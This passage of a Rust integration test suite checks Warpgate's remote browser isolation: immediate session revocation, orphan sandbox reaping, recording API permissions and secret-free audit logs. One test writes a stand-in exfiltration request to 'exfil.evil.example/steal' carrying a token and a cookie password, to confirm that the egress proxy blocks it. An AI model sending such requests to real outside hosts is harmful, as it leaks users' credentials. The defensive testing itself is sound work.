        1
    );

    // Admin performs a live target-policy edit via real PUT /@warpgate/admin/api/targets/:id
    // tightening transfer_policy to deny-all; this invokes `services.close_sessions_for_target`.
    let update_req = json!({
        "name": "hr-portal",
        "description": "Hardened transfer policy",
        "options": {
            "kind": "RemoteBrowser",
            "url": "https://hr.corp.example/",
            "allowed_origins": [],
            "allow_private_egress": false,
            "tls": {
                "mode": "Preferred",
                "verify": true
            },
            "transfer_policy": {
                "clipboard": "disabled",
                "upload": false,
                "download": false,
                "print": false
            },
            "session_limits": {}
        },
        "rate_limit_bytes_per_second": null,
        "group_id": null,
        "ticket_max_duration_seconds": null,
        "ticket_requests_disabled": false,
        "ticket_require_approval": false,
        "require_approval": false,
        "ticket_max_uses": null
    });

    let edit_start = Instant::now();
    let put_resp = harness
        .http_client
        .put(format!(
            "{}/@warpgate/admin/api/targets/{}",
            harness.base_url(),
            target_id.0
        ))
        .header("X-Warpgate-Token", &harness.admin_token)
        .json(&update_req)
        .send()
        .await
        .unwrap();
    assert_eq!(put_resp.status(), StatusCode::OK);

    // Active WS must close immediately without 60s grace and broker session must be destroyed!
    wait_for_ws_close_immediately(&mut ws, Duration::from_secs(3)).await;
    assert!(
        edit_start.elapsed() < Duration::from_secs(5),
        "live target-policy edit must bypass 60s DISCONNECT_GRACE"
    );

    harness.wait_for_broker_empty().await;
    assert!(harness.runtime.destroyed_sessions().contains(&session_id.0));

    harness.shutdown().await;
}

// ---------------------------------------------------------------------------
// 5. Active Revocation #3: Admin session close & admin target DELETE
// ---------------------------------------------------------------------------

#[tokio::test]
async fn active_revocation_admin_termination_and_target_delete_close_ws_immediately() {
    let harness = E2eHarness::start().await;

    let (alice_id, alice_token) = harness.create_user_with_token("alice").await;
    let role_id = harness.create_role("rbi-access").await;
    harness.assign_user_role(alice_id, role_id).await;

    let target_id = harness
        .create_rbi_target(
            "ops-console",
            "https://ops.corp.example/",
            RemoteBrowserTransferPolicy::default(),
        )
        .await;
    harness.assign_target_role(target_id, role_id).await;

    // Part A: Admin explicitly closes an active session via POST /@warpgate/admin/api/sessions/:id/close.
    let session_a = harness.create_session_ok(&alice_token, target_id).await;
    let mut ws_a = harness.connect_ws(&alice_token, session_a).await.unwrap();
    let _ = recv_until_connected_and_frame(&mut ws_a).await;

    let close_start = Instant::now();
    let close_resp = harness
        .http_client
        .post(format!(
            "{}/@warpgate/admin/api/sessions/{}/close",
            harness.base_url(),
            session_a.0
        ))
        .header("X-Warpgate-Token", &harness.admin_token)
        .send()
        .await
        .unwrap();
    assert!(
        close_resp.status().is_success(),
        "unexpected close status: {}",
        close_resp.status()
    );

    wait_for_ws_close_immediately(&mut ws_a, Duration::from_secs(3)).await;
    assert!(close_start.elapsed() < Duration::from_secs(5));
    harness.wait_for_broker_empty().await;
    assert!(harness.runtime.destroyed_sessions().contains(&session_a.0));

    // Part B: Admin deletes the target via DELETE /@warpgate/admin/api/targets/:id while a session is active.
    let session_b = harness.create_session_ok(&alice_token, target_id).await;
    let mut ws_b = harness.connect_ws(&alice_token, session_b).await.unwrap();
    let _ = recv_until_connected_and_frame(&mut ws_b).await;

    let del_start = Instant::now();
    let del_resp = harness
        .http_client
        .delete(format!(
            "{}/@warpgate/admin/api/targets/{}",
            harness.base_url(),
            target_id.0
        ))
        .header("X-Warpgate-Token", &harness.admin_token)
        .send()
        .await
        .unwrap();
    assert_eq!(del_resp.status(), StatusCode::NO_CONTENT);

    wait_for_ws_close_immediately(&mut ws_b, Duration::from_secs(3)).await;
    assert!(del_start.elapsed() < Duration::from_secs(5));
    harness.wait_for_broker_empty().await;
    assert!(harness.runtime.destroyed_sessions().contains(&session_b.0));

    harness.shutdown().await;
}

// ---------------------------------------------------------------------------
// 6. Crash / orphan reaping & secret-free audit verification
// ---------------------------------------------------------------------------

#[tokio::test]
async fn crash_orphan_reaping_and_secret_free_audit_verification() {
    let captured = CapturedAuditEvents::default();
    let subscriber = Registry::default().with(captured.clone());
    let _guard = tracing::subscriber::set_default(subscriber);

    // Emit one core audit sanity marker just to ensure tracing subscriber is active.
    let harness = E2eHarness::start_with_lease_ttl(Duration::from_millis(120)).await;

    let (alice_id, alice_token) = harness.create_user_with_token("alice").await;
    let role_id = harness.create_role("rbi-audit-role").await;
    harness.assign_user_role(alice_id, role_id).await;

    let secret_pass = "TopSecretPass99";
    let secret_query_token = "tok_leak_check_999";
    let target_url = format!(
        "https://admin:{secret_pass}@portal.corp.example/auth?access_token={secret_query_token}#frag"
    );

    let target_id = harness
        .create_rbi_target(
            "secret-portal",
            &target_url,
            RemoteBrowserTransferPolicy::default(),
        )
        .await;
    harness.assign_target_role(target_id, role_id).await;

    // 1. Start an active RBI session, trigger egress block + clipboard transfer block + revocation.
    let session_id = harness.create_session_ok(&alice_token, target_id).await;
    let mut ws = harness.connect_ws(&alice_token, session_id).await.unwrap();
    let _ = recv_until_connected_and_frame(&mut ws).await;

    // Trigger `rbi_egress_blocked` with sensitive path/query on disallowed host.
    let egress_sock = harness
        .egress_dir
        .join(format!("rbi-egress-{}.sock", session_id.0));
    let mut egress_stream = UnixStream::connect(&egress_sock).await.unwrap();
    egress_stream
        .write_all(
            format!(
                "GET http://exfil.evil.example/steal?token={secret_query_token} HTTP/1.1\r\nHost: exfil.evil.example\r\nCookie: sid={secret_pass}\r\n\r\n"
            )
            .as_bytes(),
        )
        .await
        .unwrap();
    let mut buf = vec![0u8; 256];
    let _ = egress_stream.read(&mut buf).await.unwrap();

    // Trigger `rbi_transfer_blocked` via disabled clipboard shortcut (Ctrl+C).
    ws.send(WsMessage::Text(
        json!({
            "type": "key",
            "event_type": "key_down",
            "key": "c",
            "code": "KeyC",
            "modifiers": 2
        })
        .to_string()
        .into(),
    ))
    .await
    .unwrap();

    // Wait for `transfer_blocked` notification back on WS.
    let deadline = tokio::time::Instant::now() + Duration::from_secs(3);
    loop {
        let rem = deadline.saturating_duration_since(tokio::time::Instant::now());
        assert!(
            !rem.is_zero(),
            "timed out waiting for transfer_blocked WS message"
        );
        let msg = tokio::time::timeout(rem, ws.next())
            .await
            .unwrap()
            .unwrap()
            .unwrap();
        if let WsMessage::Text(text) = msg
            && text.contains("transfer_blocked")
        {
            break;
        }
    }

    // Revoke via `close_sessions_for_target`.
    harness
        .services
        .close_sessions_for_target(target_id)
        .await
        .unwrap();
    wait_for_ws_close_immediately(&mut ws, Duration::from_secs(3)).await;
    harness.wait_for_broker_empty().await;

    // 2. Simulate crash artifacts:
    //    (a) An orphaned sandbox (cgroup + runtime task with no broker lease)
    //    (b) An expired broker lease whose owning Warpgate process vanished
    let orphan_id = Uuid::new_v4();
    let limits = SessionProfile::Standard.default_cgroup_limits();
    harness
        .cgroup
        .create_session_cgroup(orphan_id, &limits)
        .unwrap();
    harness.runtime.insert_orphan_task(orphan_id);

    let expired_lease_id = Uuid::new_v4();
    harness
        .broker_service
        .spawn_session(expired_lease_id, SessionProfile::Standard)
        .await
        .unwrap();
    tokio::time::sleep(Duration::from_millis(150)).await;

    let reaped = harness.broker_service.reap_orphans().await.unwrap();
    assert!(
        reaped
            .iter()
            .any(|r| r.session_id == orphan_id && r.reason == OrphanReapReason::NotInActiveLeases),
        "crashed orphan must be reaped: {reaped:?}"
    );
    assert!(
        reaped
            .iter()
            .any(|r| r.session_id == expired_lease_id && r.reason == OrphanReapReason::LeaseExpired),
        "expired lease must be reaped: {reaped:?}"
    );
    assert!(harness.cgroup.list_session_cgroups().unwrap().is_empty());
    assert!(harness.runtime.active_session_ids().is_empty());

    // 3. Verify emitted audit event types and strictly verify ZERO secret leakage!
    let events = captured.snapshot();
    let types: Vec<&str> = events
        .iter()
        .filter_map(|e| e.get("_type").map(String::as_str))
        .collect();
    for expected_type in [
        "rbi_session_admitted",
        "rbi_egress_blocked",
        "rbi_transfer_blocked",
        "rbi_session_revoked",
        "rbi_session_closed",
        "rbi_orphan_reaped",
    ] {
        assert!(
            types.contains(&expected_type),
            "missing expected audit event `{expected_type}`; captured types: {types:?}"
        );
    }

    let forbidden_substrings = [
        secret_pass,
        secret_query_token,
        alice_token.as_str(),
        harness.admin_token.as_str(),
        "/auth?",
        "access_token=",
    ];
    for ev in &events {
        let serialized = format!("{ev:?}");
        for forbidden in forbidden_substrings {
            assert!(
                !serialized.contains(forbidden),
                "audit event leaked forbidden secret `{forbidden}`: {ev:?}"
            );
        }
    }

    harness.shutdown().await;
}

#[tokio::test]
async fn rbi_session_recording_admin_api_range_live_stream_and_rbac() {
    use sea_orm::{ActiveModelTrait, ColumnTrait, EntityTrait, IntoActiveModel, QueryFilter, Set};
    use warpgate_db_entities::Parameters;
    use warpgate_db_entities::Recording::{self, RecordingKind};

    let harness = E2eHarness::start().await;

    // Enable global session recordings.
    let mut params = Parameters::Entity::get(&harness.services.db)
        .await
        .unwrap()
        .into_active_model();
    params.recordings_enable = Set(true);
    params.update(&harness.services.db).await.unwrap();

    let (alice_id, alice_token) = harness.create_user_with_token("rec-alice").await;
    let role_id = harness.create_role("rbi-rec-role").await;
    harness.assign_user_role(alice_id, role_id).await;
    let target_id = harness
        .create_rbi_target(
            "rec-portal",
            "https://portal.corp.example/app",
            RemoteBrowserTransferPolicy::default(),
        )
        .await;
    harness.assign_target_role(target_id, role_id).await;

    // 1. Start session and attach viewer so mock emits a valid JPEG frame.
    let session_id = harness.create_session_ok(&alice_token, target_id).await;
    let mut viewer_ws = harness.connect_ws(&alice_token, session_id).await.unwrap();
    let _ = recv_until_connected_and_frame(&mut viewer_ws).await;

    // Wait for the RemoteBrowser recording row to exist.
    let recording = tokio::time::timeout(Duration::from_secs(5), async {
        loop {
            if let Some(model) = Recording::Entity::find()
                .filter(Recording::Column::Kind.eq(RecordingKind::RemoteBrowser))
                .one(&harness.services.db)
                .await
                .unwrap()
            {
                return model;
            }
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
    })
    .await
    .expect("expected active RemoteBrowser recording row");
    let rec_id = recording.id;

    // 2. Non-admin user without RecordingsView is rejected on all recording endpoints.
    for path in [
        format!("/@warpgate/admin/api/recordings/{rec_id}"),
        format!("/@warpgate/admin/api/recordings/{rec_id}/data"),
        format!("/@warpgate/admin/api/recordings/{rec_id}/index"),
    ] {
        let resp = harness
            .http_client
            .get(format!("{}{path}", harness.base_url()))
            .header("X-Warpgate-Token", &alice_token)
            .send()
            .await
            .unwrap();
        assert!(
            matches!(
                resp.status(),
                StatusCode::UNAUTHORIZED | StatusCode::FORBIDDEN
            ),
            "expected 401/403 for non-admin on {path}, got {}",
            resp.status()
        );
    }
    let mut unauth_ws_req = format!(
        "ws://{}/@warpgate/admin/api/recordings/{rec_id}/stream",
        harness.addr
    )
    .into_client_request()
    .unwrap();
    unauth_ws_req
        .headers_mut()
        .insert("X-Warpgate-Token", alice_token.parse().unwrap());
    assert!(
        tokio_tungstenite::connect_async(unauth_ws_req)
            .await
            .is_err(),
        "expected non-admin WS /stream upgrade to be rejected"
    );

    // 3. Admin connects to live WS /stream while session is running.
    let mut admin_ws_req = format!(
        "ws://{}/@warpgate/admin/api/recordings/{rec_id}/stream",
        harness.addr
    )
    .into_client_request()
    .unwrap();
    admin_ws_req
        .headers_mut()
        .insert("X-Warpgate-Token", harness.admin_token.parse().unwrap());
    let (mut admin_ws, _) = tokio_tungstenite::connect_async(admin_ws_req)
        .await
        .unwrap();

    let first_msg = tokio::time::timeout(Duration::from_secs(3), admin_ws.next())
        .await
        .unwrap()
        .unwrap()
        .unwrap();
    let start_val: Value = serde_json::from_str(first_msg.to_text().unwrap()).unwrap();
    assert_eq!(start_val, json!({ "type": "start", "live": true }));

    // 4. Trigger real EgressProxy egress_blocked -> must stream live as PolicyEvent.
    let egress_sock = harness
        .egress_dir
        .join(format!("rbi-egress-{}.sock", session_id.0));
    let mut egress_stream = UnixStream::connect(&egress_sock).await.unwrap();
    egress_stream
        .write_all(b"CONNECT disallowed.example.com:443 HTTP/1.1\r\nHost: disallowed.example.com:443\r\n\r\n")
        .await
        .unwrap();
    let mut buf = vec![0u8; 256];
    let _ = egress_stream.read(&mut buf).await.unwrap();

    let mut saw_live_data = false;
    let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
    while !saw_live_data {
        let rem = deadline.saturating_duration_since(tokio::time::Instant::now());
        assert!(
            !rem.is_zero(),
            "timed out waiting for live egress_blocked data message"
        );
        let msg = tokio::time::timeout(rem, admin_ws.next())
            .await
            .unwrap()
            .unwrap()
            .unwrap();
        let val: Value = serde_json::from_str(msg.to_text().unwrap()).unwrap();
        if val["type"] == "data"
            && val["data"]["type"] == "policy_event"
            && val["data"]["event"] == "egress_blocked"
        {
            saw_live_data = true;
        }
    }

    // 5. Close session and expect live stream `{"type":"end"}`.
    harness
        .services
        .close_sessions_for_target(target_id)
        .await
        .unwrap();
    wait_for_ws_close_immediately(&mut viewer_ws, Duration::from_secs(3)).await;

    let mut saw_end = false;
    let end_deadline = tokio::time::Instant::now() + Duration::from_secs(5);
    while !saw_end {
        let rem = end_deadline.saturating_duration_since(tokio::time::Instant::now());
        assert!(
            !rem.is_zero(),
            "timed out waiting for live stream end message"
        );
        let msg = tokio::time::timeout(rem, admin_ws.next())
            .await
            .unwrap()
            .unwrap()
            .unwrap();
        let val: Value = serde_json::from_str(msg.to_text().unwrap()).unwrap();
        if val["type"] == "end" {
            saw_end = true;
        }
    }
    harness.wait_for_broker_empty().await;

    // 6. Verify REST metadata (polling briefly for `ended` to be stamped after WS end),
    // index.ndjson, and HTTP Range seek on data.ndjson.
    let meta_deadline = tokio::time::Instant::now() + Duration::from_secs(3);
    let meta_json: Value = loop {
        let meta_resp = harness
            .http_client
            .get(format!(
                "{}/@warpgate/admin/api/recordings/{rec_id}",
                harness.base_url()
            ))
            .header("X-Warpgate-Token", &harness.admin_token)
            .send()
            .await
            .unwrap();
        assert_eq!(meta_resp.status(), StatusCode::OK);
        let json_val: Value = meta_resp.json().await.unwrap();
        assert_eq!(json_val["kind"], "RemoteBrowser");
        if json_val["ended"].is_string() {
            break json_val;
        }
        assert!(
            tokio::time::Instant::now() < meta_deadline,
            "timed out waiting for recordings.ended to be populated: {json_val:?}"
        );
        tokio::time::sleep(Duration::from_millis(25)).await;
    };
    assert!(meta_json["ended"].is_string());

    let index_resp = harness
        .http_client
        .get(format!(
            "{}/@warpgate/admin/api/recordings/{rec_id}/index",
            harness.base_url()
        ))
        .header("X-Warpgate-Token", &harness.admin_token)
        .send()
        .await
        .unwrap();
    assert_eq!(index_resp.status(), StatusCode::OK);
    let index_text = index_resp.text().await.unwrap();
    let index_entries: Vec<Value> = index_text
        .lines()
        .map(|l| serde_json::from_str(l).unwrap())
        .collect();
    let kf_offset = index_entries
        .iter()
        .find_map(|e| {
            (e["type"] == "keyframe")
                .then(|| e["offset"].as_u64())
                .flatten()
        })
        .expect("expected keyframe anchor in index.ndjson");
    assert!(index_entries.iter().any(|e| e["type"] == "resize"));
    assert!(
        index_entries
            .iter()
            .any(|e| e["type"] == "event" && e["kind"] == "egress_blocked")
    );
    assert_eq!(index_entries.last().unwrap()["type"], "end");

    let range_resp = harness
        .http_client
        .get(format!(
            "{}/@warpgate/admin/api/recordings/{rec_id}/data",
            harness.base_url()
        ))
        .header("X-Warpgate-Token", &harness.admin_token)
        .header("Range", format!("bytes={kf_offset}-"))
        .send()
        .await
        .unwrap();
    assert_eq!(range_resp.status(), StatusCode::PARTIAL_CONTENT);
    let range_body = range_resp.text().await.unwrap();
    let first_line = range_body.lines().next().unwrap();
    let first_item: Value = serde_json::from_str(first_line).unwrap();
    assert_eq!(first_item["type"], "image_frame");
    assert_eq!(first_item["format"], "jpeg");

    harness.shutdown().await;
}
